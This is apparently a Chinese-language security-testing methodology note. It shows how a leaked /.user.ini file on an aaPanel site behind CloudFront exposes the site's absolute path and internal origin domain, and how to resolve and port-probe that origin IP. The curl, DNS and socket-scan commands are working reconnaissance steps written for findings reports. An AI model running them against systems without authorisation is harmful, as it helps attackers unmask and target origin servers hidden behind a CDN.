# CloudFront 后 aaPanel 默认站 /.user.ini 泄露 → 源站绝对路径 + origin 域名 → 源站 IP

## 前置
- 目标域公网可达；有系统代理时必须 --noproxy '*' / trust_env=False
- 无需任何凭据 / Cookie

## 1. 单发定性
```bash
SUB=wss.example.com
curl -sS -m 12 --noproxy '*' -D - "https://$SUB/.user.ini"
```
命中（原样回显，54 字节）：
```
HTTP/2 200
content-length: 54

open_basedir=/www/wwwroot/o-ws.examplecdn.com/:/tmp/
```
要点：
- 正文是 PHP 从 .user.ini 读到的 open_basedir，直接给出**站点根绝对路径**与**内部 origin 域名**
- 只有 aaPanel/宝塔 + PHP-FPM 环境才走这个机制

## 2. 必须做的对照（排除假阳性）
```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' https://ws.example.com/.user.ini
# 404 / 146 字节（nginx 默认 not found）→ 差异来自该 vhost 的 dotfile 未 deny
```
若两个子域都 200，说明是边缘直接缓存/统一配置，性质不同（影响面更大，但要用不同 Host 复测确认）。

## 3. origin 域名 → 源站 IP
```bash
ORIGIN=o-ws.examplecdn.com
curl -sS "https://dns.google/resolve?name=$ORIGIN&type=A" | python3 -m json.tool
dig +short "$ORIGIN"
```
回显示例：
```json
{"Status":0,"Answer":[{"name":"o-ws.examplecdn.com.","type":1,"data":"35.78.58.138"}]}
```
→ 命名规则可外推：`o-<site>.<brand>cdn.com` 常用于承载单站点 origin，逐个解析能拼出源站集群。

## 4. 源站可达性判定（决定情报还是缺口）
```bash
python3 - <<'PY'
import socket
for ip,port in [("35.78.58.138",443),("35.78.58.138",80),("35.78.58.138",8888),("1.1.1.1",443)]:
    s=socket.socket(); s.settimeout(5)
    try:
        s.connect((ip,port)); print(f"{ip}:{port} OPEN")
    except Exception as e:
        print(f"{ip}:{port} {type(e).__name__}")
    finally:
        s.close()
PY
```
结果：源站三个端口全 TimeoutError、对照 1.1.1.1:443 OPEN → 源站只放行 CloudFront 回源段。
此时结论写「源站定位情报」即可，不要写成可直连/可接管。

## 判据汇总
| 现象 | 结论 |
|---|---|
| /.user.ini 200 + open_basedir 正文 | vhost dotfile 未 deny，绝对路径泄露 |
| 同族其它子域 404 | 排除边缘通用行为，确认为单 vhost 配置缺陷 |
| origin 域名有 A 记录 | 源站 IP 归属成立 |
| 源站端口全超时 | 只能用于定位，无法直接利用 |